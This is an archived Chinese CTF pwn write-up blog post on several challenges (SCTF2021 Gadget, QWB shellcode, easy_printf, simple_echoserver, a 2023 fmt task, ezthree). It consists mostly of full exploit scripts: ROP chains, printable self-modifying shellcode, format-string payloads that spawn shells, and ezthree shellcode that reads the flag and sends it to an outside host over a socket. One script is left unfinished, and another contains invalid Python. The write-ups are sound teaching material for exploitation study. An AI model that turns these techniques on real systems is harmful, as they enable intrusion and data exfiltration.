---
title: 杂题录
author: ixout
blog_name: ixout's blog
blog_url: https://ixout.github.io/
source_url: https://ixout.github.io/posts/4584
published_at: '2023-12-11'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- 杂题
summary: 有意思的题目
license: 版权归原作者所有
content_hash: sha256:c782429b2ea0e1d8a09e4319b613fb12e2865840b5fc301f213cd314f33b7c04
---

> **原文标题**：杂题录
> **作者 / 博客**：ixout（[ixout's blog](https://ixout.github.io/)）
> **原文链接**：<https://ixout.github.io/posts/4584>
> **发布日期**：2023-12-11 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# SCTF2021 Gadget

**标签:retf|侧信道攻击|沙盒**

程序是静态链接

```
[*] '/home/aichch/pwn/gadget'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)

line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000000  A = sys_number
 0001: 0x25 0x03 0x00 0x40000000  if (A > 0x40000000) goto 0005
 0002: 0x15 0x03 0x00 0x00000005  if (A == fstat) goto 0006
 0003: 0x15 0x02 0x00 0x00000000  if (A == read) goto 0006
 0004: 0x15 0x01 0x00 0x00000025  if (A == alarm) goto 0006
 0005: 0x06 0x00 0x00 0x00000000  return KILL
 0006: 0x06 0x00 0x00 0x7fff0000  return ALLOW
```

程序有seccomp只允许三个系统调用

传统的orw,因为只有`read`，`open`和`write`都被禁用而无法使用。

再回到程序本身程序读取时存在栈溢出,这是主要的漏洞点

不过可以观察到沙盒并没有限制系统的ARCH,同时fstat的系统调用号在32位中恰好是open的系统调用

搜索gadget,可以发现存在retf,retf可以用来切换32位模式(ropper搜索并没有找到这个gadget,但ROPgadget找到了,ropper也可以找到不过要用—instructions选项,因此找gadget还是要小心一点)

此时open的问题解决了,但还有一个问题,就是程序没有输出,一个可行的方案是采用侧信道的方式逐个输出

> 侧信道攻击：在程序无法回显时，通过程序反馈的信息对进行flag逐位爆破。

恰好程序中有这么一段gadget

`cmp byte ptr [rax - 0x46], cl; push rbp; ret 0x5069;`

和一段无限循环的代码

`.text:0000000000405837 EB FE jmp short loc_405837`

用这两部分代码来探测是否爆破成功

**exp:**

```py
from pwn import *
context(os = "linux", arch = "amd64")
#context(log_level = 'debug')
elf = ELF("./gadget")
possible_list = "0123456789_abcdefghijklmnopqrstuvwxyz{}"

bss_addr = elf.bss() + 0x500
pop_rax_ret = 0x401001
pop_rbx_r14_r15_rbp_ret = 0x403072
pop_rcx_ret = 0x40117b
pop_rdi_rbp_ret = 0x401734
pop_rdi_jmp_rax = 0x402be4
pop_rsi_r15_rbp_ret = 0x401732
mov_rsi_r15_mov_rdx_r12_call_r14 = 0x402c04 # call -> push + jmp
pop_r12_r14_r15_rbp_ret = 0x40172f
pop_rsp_ret = 0x409d1c # mov edi,...
pop_rbp_ret = 0x401102
syscall_pop_rbp_ret = 0x401165
int_0x80_ret = 0x4011f3
retf_addr = 0x4011ed
cmp_addr = 0x408266 # cmp byte ptr [rax - 0x46], cl ; push rbp ; ret 0x5069
jnz_addr = 0x405831 # jnz  0x405837
loop = 0x405837 # jmp  0x405837

def pwn(index, char):
	payload = b'\x00'*0x38
	payload += p64(pop_rax_ret) + p64(0) + p64(pop_rdi_rbp_ret) + p64(0)*2
	payload += p64(pop_r12_r14_r15_rbp_ret) + p64(0x100) + p64(syscall_pop_rbp_ret) + p64(bss_addr) + p64(0)
	payload += p64(mov_rsi_r15_mov_rdx_r12_call_r14) + p64(pop_rsp_ret) + p64(bss_addr + 8)
	io.send(payload.ljust(0xC0, b'\x00'))
	sleep(0.1)
	payload = b'./flag\x00\x00' + p64(pop_rax_ret) + p64(5)
	payload += p64(pop_rbx_r14_r15_rbp_ret) + p64(bss_addr) + p64(0)*3
	payload += p64(pop_rcx_ret) + p64(0)
	payload += p64(retf_addr) + p32(int_0x80_ret) + p32(0x23)
	payload += p32(retf_addr) + p32(pop_rax_ret) + p32(0x33) + p64(0)
	payload += p64(pop_rdi_rbp_ret) + p64(3) + p64(0)
	payload += p64(pop_rsi_r15_rbp_ret) + p64(bss_addr + 0x200) + p64(0)*2 + p64(syscall_pop_rbp_ret) + p64(0)
	payload += p64(pop_rax_ret) + p64(bss_addr + 0x200 + 0x46 + index)
	payload += p64(pop_rcx_ret) + p64(char)
	payload += p64(pop_rbp_ret) + p64(jnz_addr)
	payload += p64(cmp_addr)
	io.send(payload)

if __name__ == '__main__':
	pos = 0
	flag = ""
	while True:
		left, right = 0, len(possible_list)-1
		for i in possible_list :
			io = process('./gadget')
			pwn(pos, ord(i))
			try:
				io.recv(timeout = 1)
				io.close()
			except:
				flag += i
				print(flag)
				io.close()
				break
		if i == '}' :
			break
		pos = pos + 1
	success(flag)
```

当爆破成功时,程序就会段错误,那么调用recv时就会立即捕获到错误,以此判断成功

当爆破失败时,程序就会进入无限循环,从而自行结束开始下一次运行

# 2021强网杯 shellcode

**标签:retf|侧信道攻击|沙盒|可见字符shellcode|SMC**

这一题与上一题一个套路

程序就只由一段代码构成,看来应该是手搓的elf

开启了沙盒只允许有限几个系统调用

```c
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000000  A = sys_number
 0001: 0x15 0x06 0x00 0x00000005  if (A == fstat) goto 0008
 0002: 0x15 0x05 0x00 0x00000025  if (A == alarm) goto 0008
 0003: 0x15 0x03 0x00 0x00000004  if (A == stat) goto 0007
 0004: 0x15 0x03 0x00 0x00000000  if (A == read) goto 0008
 0005: 0x15 0x02 0x00 0x00000009  if (A == mmap) goto 0008
 0006: 0x15 0x01 0x00 0x000000e7  if (A == exit_group) goto 0008
 0007: 0x06 0x00 0x00 0x00000000  return KILL
 0008: 0x06 0x00 0x00 0x7fff0000  return ALLOW
```

程序执行的内容很简单

mmap分配一块rwx的内存,向其中读入数据作为shellcode运行

不过限制读入的shellcode必须要由可见字符构成,这个限制就使得很多汇编代码无法使用,包括syscall等等,可以使用smc绕过

延续上一题的思路需要使用retf,但是这题与上一题不同在于其没有bss段,所以在切换系统宽度时会出错

这时候可以自己指定地址mmap一块内存

**exp:**

```py
from pwn import *
#context(log_level = 'debug')

possible_list = "-0123456789abcdefghijklmnopqrstuvwxyz{}"

shellcode_open_x86 = '''
		/*fp = open("flag")*/
		mov esp,0x40404140
		push 0x67616c66
		push esp
		pop ebx
		xor ecx,ecx
		mov eax,5
		int 0x80
		push 0x33
		push 0x4040405E
		retf
	'''

shellcode_read_flag = '''
		/*read(fp,buf,0x70)*/
		mov rdi,3
		mov rsi,rsp
		mov rdx,0x70
		xor rax,rax
		syscall
	'''

shellcode_read_flag += F'''
		cmp byte ptr[rsi+{pos}], {char}
		ja loop
		ret
		loop:
		jmp loop
	'''

shellcode_open_x86 = asm(shellcode_open_x86, arch = 'i386', os = 'linux')
shellcode_read_flag = asm(shellcode_read_flag, arch = 'amd64', os = 'linux')

syscall_retfq = '''
		push rdx
		pop rdx
	'''

shellcode_mmap = '''
		/*mmap(0x40404040,0x7e,7,34,0,0)*/
		push 0x40404040 /*set rdi*/
		pop rdi

		push 0x7e /*set rsi*/
		pop rsi

		push 0x40 /*set rdx*/
		pop rax
		xor al,0x47
		push rax
		pop rdx

		push 0x40 /*set r8*/
		pop rax
		xor al,0x40
		push rax
		pop r8

		push rax /*set r9*/
		pop r9

		/*syscall*/
		push rbx
		pop rax
		push 0x5d
		pop rcx
		xor byte ptr[rax+0x31],cl
		push 0x5f
		pop rcx
		xor byte ptr[rax+0x32],cl

		push 0x22 /*set rcx*/
		pop rcx

		push 0x40/*set rax*/
		pop rax
		xor al,0x49
	'''

shellcode_read = '''
		/*read(0,0x40404040,0x70)*/
		push 0x40404040
		pop rsi
		push 0x40
		pop rax
		xor al,0x40
		push rax
		pop rdi
		push 0x70
		pop rdx

		push rbx
		pop rax
		push 0x5d
		pop rcx
		xor byte ptr[rax+0x55],cl
		push 0x5f
		pop rcx
		xor byte ptr[rax+0x56],cl

		push rdx
		pop rax
		xor al,0x70
	'''

shellcode_retfq = '''
		push rbx
		pop rax
		xor al,0x40

		push 0x72
		pop rcx
		xor byte ptr[rax+0x3a],cl
		push 0x68
		pop rcx
		xor byte ptr[rax+0x3a],cl
		push 0x47
		pop rcx
		sub byte ptr[rax+0x3b],cl
		push 0x48
		pop rcx
		sub byte ptr[rax+0x3b],cl
		push 0x23
		push 0x40404040
	'''

def pwn(pos, char):
	shellcode = shellcode_mmap
	shellcode += syscall_retfq
	shellcode += shellcode_read
	shellcode += syscall_retfq
	shellcode += shellcode_retfq
	shellcode += syscall_retfq
	shellcode = asm(shellcode, arch = 'amd64', os = 'linux')
	io.sendline(shellcode)
	sleep(0.1)
	io.sendline(shellcode_open_x86 + shellcode_read_flag)

if __name__ == '__main__':
	start = time.time()
	pos = 0
	flag = ""
	while True:
		left, right = 0, len(possible_list)-1
		while left < right :
			mid = (left + right) >> 1
			io = process('./pwn')
			pwn(pos, ord(possible_list[mid]))
			try:
				io.recv(timeout = 1)
				left = mid + 1
			except:
				right = mid
			io.close()
		flag += possible_list[left]
		print(flag)
		if possible_list[left] == '}' :
			break
		pos = pos + 1
	success(flag)
	end = time.time()
	success("time:\t" + str(end - start) + "s")
```

网上找的exp,看了一下,每一段代码都有使用smc,但实际上在mmap后如果调用一个read往新mmap的内存写上想要的指令就不需要smc了

即第一次需要smc时构造

```
mmap(addr,len....)
read(0,addr,len)
jmp addr
```

# easy_printf

**标签:格式化字符串|printf触发malloc|%a占位符**

保护机制全开

```
[*] '/home/aichch/pwn/easy_printf'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
    FORTIFY:  Enabled
```

程序的主体就是两个printf的格式化字符串攻击,不过一个是正常的print但使用一次就会使用系统调用退出,还有一个是削弱了格式化字符串漏洞的__printf_chk函数

```c
if ( v5 == '2' )
{
  puts("Enjoy you the last time!");
  s[(int)read(0, s, 0x80uLL)] = 0;
  printf(s);
  v3 = sys_exit_group(0);
}
else if ( v5 != '3' )
{
  if ( v5 == '1' )
  {
    puts("Your fmt: ");
    memset(s, 0, 0x90uLL);
    s[(int)read(0, s, 5uLL)] = 0;
    __printf_chk(1LL, s, 0LL, 0LL, 0LL, 0LL);
    close(1);
  }
  else
  {
    puts("Invalid choice!");
  }
```

比较常见的思路是先泄露栈再利用%n打rop,但因为printf只能使用一次就比较难办了

__printf_chk对格式化字符串的限制很大,几乎没有什么可利用的功能了

这就需要用到一个暂时还搞不太清楚原理的知识点,在__printf_chk函数格式化字符串用且只能用一个或者两个%a填充,能够打印出来stdin和stdout指针,以此泄露libc

```
%a
0x0.07f6e76f5498p-1022
%a%a
0x0.07ffa5ebb098p-10220x0.07ffa5ebb16ap-1022
%a%a%a
null
```

虽然不太懂原理,而且本地另写一个程序并没有复现成功,但在应对__printf_chk时不失为一个尝试

此后还要利用printf在输出超过65535长度的内容时会触发malloc这个知识点,并以此为基础修改malloc_hook为one_gadget并触发

**exp:**

```py
from pwn import *

def fmtstr2(offset, addr, data, written):
	global cnt = 0
	payload = b''
	address = b''
	for x in data:
		cur = x
		if cur >= written&0xff:
			to_add = cur - (written&0xff)
		else:
			to_add = 0x100 + cur - (written&0xff)
		round = b''
		if to_add != 0:
			round += "%{}c".format(to_add).encode()
		round += "%{}$hhn".format(offset+cnt+len(data)*2).encode()
		assert(len(round) <= 0x10)
		written += to_add
		payload += round
		address += p64(addr+cnt)
		cnt+=1
	# trigger malloc
	return (payload+b"%65537c").ljust(0x50,b"_") + address

libc = ELF("/lib/x86_64-linux-gnu/libc.so.6",checksec=False)
p = process("./easy_printf")
#gdb.attach(p)
p.recvuntil(b"Your choice: ")
p.sendline(b'1')
p.recvuntil(b"Your fmt: ")
p.send(b"%a%a\n")
p.recvuntil(b'0x0.0')
libc.address = (int(p.recv(11),16) << 4) - libc.symbols["_IO_2_1_stdin_"]
hook_addr=libc.sym['__malloc_hook']
info("libc:" + hex(libc.address))
info("malloc_hook:"+hex(hook_addr))
one=libc.address+0xe3b04
info("one:"+hex(one))
p.recvuntil("\n")
p.sendline(b'2')
pause()
payload = fmtstr2(6,hook_addr,p64(one)[:6],0)

p.send(payload)

sleep(1)

p.interactive()
```

这里看ruan师傅的exp还学到了格式化字符串的%n的一个新姿势

即%hhn只写一个字节,如果写的数大于255那么只保留最后一个字节的数据

以此来稳定构造格式化字符串任意写

# 2020tctf-simple_echoserver

**标签:格式化字符串|*占位符**

checksec发现保护全开

看一下程序的流程,读入name和phonenumber

拼接格式化字符串后由stderr输出,此处存在格式化字符串漏洞,不过只能利用一次

```c
int __fastcall sub_13C1(__int64 a1)
{
  snprintf(byte_4060, 0x100uLL, "[USER] name: %s; phone: %ld\n", (const char *)a1, *(_QWORD *)(a1 + 256));
  return fprintf(stderr, byte_4060);
}
```

也就是要一次利用printf的机会就完成利用,这就难办了

在没有其他帮助下,正常来说应该最少要两次格式化字符串利用才能完成利用

这里学到一个新姿势`*占位符`,*占位符以对应的函数参数的值作为一次变量输出的宽度

例如`printf("%*c%n",123,'a',&var);`就会输出123宽度的字符a

结合*??$即可获取栈上任意的值作为宽度

但这又有什么用呢?

如果我们结合%n,那么加上之前输出的宽度,岂不是可以在无输出的情况下完整的写一个地址

那么思路就有了

断点下在fprintf处

```c
pwndbg> stack 50
00:0000│ rsp 0x7fff7221d658 —▸ 0x55d2c7dcf41a ◂— nop
01:0008│     0x7fff7221d660 ◂— 0x0
02:0010│     0x7fff7221d668 —▸ 0x55d2c7dd2160 ◂— '%*48$c%801983c%26$n%221c%7$hhn'
03:0018│ rbp 0x7fff7221d670 —▸ 0x7fff7221d790 —▸ 0x7fff7221d7b0 ◂— 0x0
04:0020│     0x7fff7221d678 —▸ 0x55d2c7dcf443 ◂— lea rdi, [rip + 0xc5b]
05:0028│     0x7fff7221d680 —▸ 0x7fe104ff78a0 (_IO_helper_jumps) ◂— 0x0
06:0030│     0x7fff7221d688 —▸ 0x7fe104e9fb9f (_IO_file_underflow+383) ◂— test rax, rax
07:0038│     0x7fff7221d690 —▸ 0x7fff7221d790 —▸ 0x7fff7221d7b0 ◂— 0x0
08:0040│     0x7fff7221d698 —▸ 0x7fe104e70d3f (printf+175) ◂— mov rcx, qword ptr [rsp + 0x18]
09:0048│     0x7fff7221d6a0 ◂— 0x3000000008
0a:0050│     0x7fff7221d6a8 ◂— 0x0
0b:0058│     0x7fff7221d6b0 ◂— 0x40584a0
0c:0060│     0x7fff7221d6b8 ◂— 0xffffffffffffffff
0d:0068│     0x7fff7221d6c0 —▸ 0x7fff7221d8a0 ◂— 0x1
0e:0070│     0x7fff7221d6c8 ◂— 0xa /* '\n' */
0f:0078│     0x7fff7221d6d0 —▸ 0x7fff7221d770 —▸ 0x7fff7221d790 —▸ 0x7fff7221d7b0 ◂— 0x0
10:0080│     0x7fff7221d6d8 —▸ 0x55d2c7dcf0f0 ◂— endbr64
11:0088│     0x7fff7221d6e0 —▸ 0x7fff7221d8a0 ◂— 0x1
12:0090│     0x7fff7221d6e8 ◂— 0x0
13:0098│     0x7fff7221d6f0 ◂— 0x0
14:00a0│     0x7fff7221d6f8 —▸ 0x55d2c7dcf348 ◂— mov rcx, qword ptr [rbp - 0x18]
15:00a8│     0x7fff7221d700 —▸ 0x7fe104ff84a0 (_IO_file_jumps) ◂— 0x0
16:00b0│     0x7fff7221d708 —▸ 0x7fff7221d728 —▸ 0x7fe104ea0f00 (_IO_doallocbuf+128) ◂— add esp, dword ptr [rsi + 0xf]
17:00b8│     0x7fff7221d710 ◂— '111111111111111111111111'
... ↓        2 skipped
1a:00d0│     0x7fff7221d728 —▸ 0x7fe104ea0f00 (_IO_doallocbuf+128) ◂— add esp, dword ptr [rsi + 0xf]
1b:00d8│     0x7fff7221d730 —▸ 0x55d2c7dd217e ◂— 0x0
1c:00e0│     0x7fff7221d738 —▸ 0x55d2c7dd217e ◂— 0x0
1d:00e8│     0x7fff7221d740 —▸ 0x7fff7221d770 —▸ 0x7fff7221d790 —▸ 0x7fff7221d7b0 ◂— 0x0
1e:00f0│     0x7fff7221d748 —▸ 0x55d2c7dcf28d ◂— mov r12d, eax
1f:00f8│     0x7fff7221d750 ◂— 0x100c7dcf4e0
20:0100│     0x7fff7221d758 ◂— 0x66e1ab4a80f8bd00
21:0108│     0x7fff7221d760 —▸ 0x55d2c7dcf4e0 ◂— endbr64
22:0110│     0x7fff7221d768 —▸ 0x55d2c7dcf4e0 ◂— endbr64
23:0118│     0x7fff7221d770 —▸ 0x7fff7221d790 —▸ 0x7fff7221d7b0 ◂— 0x0
24:0120│     0x7fff7221d778 —▸ 0x55d2c7dcf3b3 ◂— mov rdx, qword ptr [rbp - 8]
25:0128│     0x7fff7221d780 ◂— 0x0
26:0130│     0x7fff7221d788 ◂— 0x66e1ab4a80f8bd00
27:0138│     0x7fff7221d790 —▸ 0x7fff7221d7b0 ◂— 0x0
28:0140│     0x7fff7221d798 —▸ 0x55d2c7dcf4d0 ◂— mov eax, 0
29:0148│     0x7fff7221d7a0 —▸ 0x7fff7221d8a0 ◂— 0x1
2a:0150│     0x7fff7221d7a8 ◂— 0x0
2b:0158│     0x7fff7221d7b0 ◂— 0x0
2c:0160│     0x7fff7221d7b8 —▸ 0x7fe104e33083 (__libc_start_main+243) ◂— mov edi, eax
```

`2c:0160│`对应的参数偏移是48,于是%*48$c,打印0x7ffff7de6083宽度(有点哈人,幸好alarm给了600秒，而且还重定向了错误流)的字符出来

然后通过`16:00b0`%n改写`1a:00d0`为one_gadget

再然后就要考虑如何将返回流劫持到该处,发现程序会两次回栈,所以可以通过`03:0018│`修改`27:0138`处的rbp值,使第二次回栈的时候进入控制的流

于是**exp:**

```py
from pwn import *
import sys

context.arch = 'amd64'

dev_null = open("/dev/null","w")
p = process("./se",stderr=dev_null)

p.recvuntil("Your name: ")
gdb.attach(p,'''b fprintf
b *$rebase(0x1335)''')
pause()
p.send("%*48$c%801983c%26$n%221c%7$hhn\n")

p.recvuntil("Your phone: ")

p.sendline("1"*0x18)
p.recvuntil("yourself!")
p.send("~.\n")
p.interactive()
```

这里还有最后一个槛,不算难但要发现着实有点困难

就是要在栈上构造出一个指向栈上的函数地址的栈,即出现`03:0018`这样的栈

正常来到fprintf并没有这样一个栈内存

不过很巧的是可以发现`16:00b0`处的值始终指向我们输入的字符的结尾

而在`1a:00d0`处有一个函数指针,所以如果刚好发送18个数字字符的话,就能获得一个满足要求的栈内存了

## /dev/null

`/dev/null` 是一个特殊的设备文件，用于丢弃数据。在Unix-like系统中，`/dev/null` 表示空设备，写入它的数据会被丢弃，读取它则会立即得到一个文件结尾（End-of-File）。

# 2023第六届强网拟态-fmt

**标签:格式化字符串**

这题一个难点在于格式化字符串不在栈上

当然影响其实并不很大

首先程序会打印一个栈地址的最后两个字节

断在printf

```c
00:0000│ rsp 0x7fffffffde48 —▸ 0x555555555250 (main+167) ◂— mov edi, 0
01:0008│     0x7fffffffde50 —▸ 0x7fffffffdf50 ◂— 0x1
02:0010│     0x7fffffffde58 ◂— 0xafe57b979d2b8b00
03:0018│ rbp 0x7fffffffde60 ◂— 0x0
04:0020│     0x7fffffffde68 —▸ 0x7ffff7de6083 (__libc_start_main+243) ◂— mov edi, eax
05:0028│     0x7fffffffde70 ◂— 0x50 /* 'P' */
06:0030│     0x7fffffffde78 —▸ 0x7fffffffdf58 —▸ 0x7fffffffe2aa ◂— '/home/aichch/pwn/fmt'
```

可以发现此时栈上有一个三级栈指针06:0030

那么先利用%n修改0x7fffffffe2aa为0x7fffffffe248,再利用%n修改0x555555555250为read的地址

就可以多次利用格式化字符串漏洞了

泄露,打one_gadget就能完成利用

**exp:(自己写的未完成但大致是这么个思路)**

```py
from pwn import*

elf_path='./fmt'

libc=ELF('/lib/x86_64-linux-gnu/libc.so.6')

elf=ELF(elf_path)
context.binary=elf_path

context.log_level='debug'

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:log.success('{} = {:#x}'.format(name, addr))

def dbg(script = 0):
    if(script):
        gdb.attach(p, script)
    else:
        gdb.attach(p)
        pause()

p=process(elf_path)

stack=int(ru(b'\n',drop=True)[-4:],16)-12
leak("stack",stack)
dbg()
payload=b'%p'*9
payload+="%{}c%hn".format(stack-90).encode()
written=stack&0xff
if written<=0x23:
	n=0x23-written
else:
	n=0x100-written+0x23
payload+="%{}c%39$hhn".format(n).encode()
payload+=b'%9$p%13$p'
s(payload)

r(90)
ru(b'0x')
libc.address=int(r(12),16)-libc.sym['__libc_start_main']-243
leak("libc",libc.address)
ru(b'0x')
text=int(r(12),16)-0x11a9
leak("text:",text)

payload=
irt()
```

别人的**exp:**

```py
from pwn import *
import sys
context.log_level = "debug"
context.terminal = ["/bin/tmux","sp","-h"]
context(arch='amd64',os='linux')
def fmt(sh, data):
    data = data.ljust(0x100, '\x00')
    sh.send(data)

def write_data(sh, atk_addr, write_data):
    def build(x):
        if x == 0:
            return ""
        return "%{}c".format(x)

    for target_addr in range(atk_addr, atk_addr + len(write_data), 2):
        idx = target_addr - atk_addr
        part_data = u16(write_data[idx: idx + 2])

        payload = "%{}c".format(main) + "%39$hhn"
        payload += build((target_addr + 0x10000 - main) & 0xFFFF) + "%27$hn"
        fmt(sh, payload)

        payload = "%{}c".format(main) + "%39$hhn"
        payload += build((part_data + 0x10000 - main) & 0xFFFF) + "%41$hn"
        fmt(sh, payload)

main = 0x23
retn = 0xC4
# sh = process('./fmt')
sh = remote(sys.argv[1], 9999)
sh.recvuntil('Gift: ')
stack_ret = int(sh.recvline(), 16) - 0xC
log.success("stack_ret:\t" + hex(stack_ret))

first = "%c" * 9
first += "%{}c%hn".format((stack_ret-9) & 0xFFFF)
first += "%{}c%39$hhn".format((main - stack_ret) & 0xFF)
# gdb.attach(sh)
# pause()
fmt(sh, first)
# sh.interactive()

fmt(sh, "%{}c%39$hhn%9$p%11$p\n".format(main & 0xFF))
sh.recvuntil('0x')
libc_base = int(sh.recvuntil('0x', drop=True), 16) - 0x24083
log.success("libc_base:\t" + hex(libc_base))
stack = int(sh.recvline(), 16)
log.success("stack:\t" + hex(stack))
stack_rop = stack - 0x108
pop_rdi_addr = libc_base + 0x23b6a
bin_sh_addr = libc_base + 0x1b45bd
system_addr = libc_base + 0x52290
write_data(sh, stack_rop, p64(pop_rdi_addr) + p64(bin_sh_addr) + p64(system_addr))
fmt(sh, "%{}c".format(retn) + "%39$hhn")
sh.interactive()
```

## printf的一个细节问题

看两段代码

```py
payload="%{}c%11$hn".format(stack).encode()
written=stack&0xff
if written<=0x23:
	n=0x23-written
else:
	n=0x100-written+0x23
payload+="%{}c%39$hhn".format(n).encode()
payload+=b'%9$p%13$p'
s(payload)
```

```py
payload=b'%p'*9
payload+="%{}c%hn".format(stack-90).encode()
written=stack&0xff
if written<=0x23:
	n=0x23-written
else:
	n=0x100-written+0x23
payload+="%{}c%39$hhn".format(n).encode()
payload+=b'%9$p%13$p'
```

这两段代码的目的,都是两次连接修改来写printf的返回地址

且效果上看过去是一致的,但实际上第一段代码并不能按照预期工作,仅仅是修改了第一部分的指针，确实做出了一个指向 `printf` 返回地址的指针，但第二部分通过刚刚做出的指针并没有成功修改掉 `printf` 函数的返回地址

原理暂时不清楚,但得出的结论是,要像这样通过修改中间指针来指向修改某一个内存,连接过程不能两个都是用`$`写法,其中一个得是利用正常顺序排列得出

### 非$格式化顺序

**非$指定的%参数单独计数**,按顺序对应各个参数

例如`printf("%d%2$d%d",1,2,3)`

打印结果是122,即$不加入普通参数的记数

在本题中就选择以9个%p和1个%c填充,使得%hn对应相对格式化字符串的第11个参数

# 2022鹏城杯-ezthree

**标签:socket**本地进程间通信

这题感觉挺有意思,但怎么都找不到附件下载

不过好在程序很简单,直接就着别人的wp也勉强能行

保护是全部开启

前面的代码分析了一坨,结果发现最后压根用不上

真正有用的代码只有下面这段

```c
memset(shellcode, 0x90, 0x1000uLL);
if ( LODWORD(s[5]) )//要满足这个条件只需要在开始输入的时候进行一些溢出即可
{
  sub_E10("You want to do sometings ?\n");
  readshellcode((char *)shellcode + 4056, 40LL);
  close(0);
  close(1);
  close(2);
  memcpy(shellcode, &unk_203010, 0x3DuLL);
  shellcode();
}
```

重点关注这串代码,先是读入shellcode然后关闭了标准流,导致没有任何输出

然后还会在shellcode处开始处移入这一串代码

![](./images/01.webp)

这导致了除了rip以外所有的寄存器都被清空了,特别是rsp,这使得我们几乎无法正常运行有用的代码

这里可以利用到一个知识点fs寄存器存储着tls结构

**fs:[0x300]存储着一个栈指针**,因此可以利用这个进行恢复rsp

之后利用mprotect修改栈权限,并在之前的输入中提前输入一些汇编代码,之后调试获得偏移就能执行更多代码了

但现在还有一个非常致命的问题,文件的所有流都被关闭了,这意味着无论是getshell还是orw都无法获得输出

因此这里用到了一个socket通信的技巧

```py
from pwn import*

#p=remote('114.116.233.171',8888)
p=process('./pwn')
context(os="linux",arch="amd64",log_level='debug')

def ret():
    p.sendlineafter("code > ","ret")

def zero():
    p.sendlineafter("code > ","zero")

def nop():
    p.sendlineafter("code > ","nop")

def jmp(addr):
    p.sendlineafter("code > ","jmp")
    p.sendline(str(addr))

def movrax(addr):
    p.sendlineafter("code > ","movrax")
    p.sendline(str(addr))

#gdb.attach(p, "b *$rebase(0x185E)")

serv_addr = 0x420001 # serv_addr

shellcode=asm("""
		mov rax, 41
		mov rdi, 2
		mov rsi, 1
		mov rdx, 0
		syscall
		push 0
		mov rcx, 0xABE97472EE260002
		push rcx
		mov rsi, rsp
		xor rdi, rdi
		mov rax, 42
		mov rdx, 0x10
		syscall
		jmp $+0x32
	""")

shellcode+="b"*0x30

shellcode+=asm("""
		push 0x67616c66
		mov rax, 2
		xor rdx, rdx
		mov rdi, rsp
		xor rsi, rsi
		syscall

		xor rdi, rdi
		xchg rdi, rax
		mov rsi, rsp
		mov rdx, 0x50
		syscall

		xor rdi, rdi
		mov rax, 1
		syscall

	""")

p.recvuntil(">> ")
p.sendline(shellcode+"a"*0x20)

p.recvuntil("> ")
p.sendline("aaaa")

shell=asm("""
		mov rsp, fs:[0x300]
		push 0x1000
		pop rsi
		push 7
		pop rdx
		push 0xA
		pop rax
		mov rdi, rsp
		and rdi, 0xFFFFFFFFFFFFF000
		syscall
		sub rsp,0x67
		jmp rsp
	""")

p.recvline()
#gdb.attach(p)
#pause()
p.send(shell)
p.interactive()
```

再在服务器上监听对应的端口`nc -l 9988`,可见顺利接收到了flag

![](./images/02.webp)

## socket通信

只针对这题用到的客户端

```c
int __sys_socket(int family, int type, int protocol)
```

第一个参数和第三个参数,协议族

```c
/* Supported address families. */
#define AF_UNSPEC	0
#define AF_UNIX		1	/* Unix domain sockets 		*/
#define AF_LOCAL	1	/* POSIX name for AF_UNIX	*/
#define AF_INET		2	/* Internet IP Protocol 	*/
#define AF_AX25		3	/* Amateur Radio AX.25 		*/
#define AF_IPX		4	/* Novell IPX 			*/
#define AF_APPLETALK	5	/* AppleTalk DDP 		*/
#define AF_NETROM	6	/* Amateur Radio NET/ROM 	*/
#define AF_BRIDGE	7	/* Multiprotocol bridge 	*/
#define AF_ATMPVC	8	/* ATM PVCs			*/
#define AF_X25		9	/* Reserved for X.25 project 	*/
#define AF_INET6	10	/* IP version 6			*/
#define AF_ROSE		11	/* Amateur Radio X.25 PLP	*/
#define AF_DECnet	12	/* Reserved for DECnet project	*/
#define AF_NETBEUI	13	/* Reserved for 802.2LLC project*/
#define AF_SECURITY	14	/* Security callback pseudo AF */
#define AF_KEY		15      /* PF_KEY key management API */
#define AF_NETLINK	16
#define AF_ROUTE	AF_NETLINK /* Alias to emulate 4.4BSD */
#define AF_PACKET	17	/* Packet family		*/
#define AF_ASH		18	/* Ash				*/
#define AF_ECONET	19	/* Acorn Econet			*/
#define AF_ATMSVC	20	/* ATM SVCs			*/
#define AF_RDS		21	/* RDS sockets 			*/
#define AF_SNA		22	/* Linux SNA Project (nutters!) */
#define AF_IRDA		23	/* IRDA sockets			*/
#define AF_PPPOX	24	/* PPPoX sockets		*/
#define AF_WANPIPE	25	/* Wanpipe API Sockets */
#define AF_LLC		26	/* Linux LLC			*/
#define AF_IB		27	/* Native InfiniBand address	*/
#define AF_MPLS		28	/* MPLS */
#define AF_CAN		29	/* Controller Area Network      */
#define AF_TIPC		30	/* TIPC sockets			*/
#define AF_BLUETOOTH	31	/* Bluetooth sockets 		*/
#define AF_IUCV		32	/* IUCV sockets			*/
#define AF_RXRPC	33	/* RxRPC sockets 		*/
#define AF_ISDN		34	/* mISDN sockets 		*/
#define AF_PHONET	35	/* Phonet sockets		*/
#define AF_IEEE802154	36	/* IEEE802154 sockets		*/
#define AF_CAIF		37	/* CAIF sockets			*/
#define AF_ALG		38	/* Algorithm sockets		*/
#define AF_NFC		39	/* NFC sockets			*/
#define AF_VSOCK	40	/* vSockets			*/
#define AF_KCM		41	/* Kernel Connection Multiplexor*/
#define AF_QIPCRTR	42	/* Qualcomm IPC Router          */
#define AF_SMC		43	/* smc sockets: reserve number for
				 * PF_SMC protocol family that
				 * reuses AF_INET address family
				 */
#define AF_XDP		44	/* XDP sockets			*/
#define AF_MCTP		45	/* Management component
				 * transport protocol
				 */

#define AF_MAX		46	/* For now.. */

/* Protocol families, same as address families. */
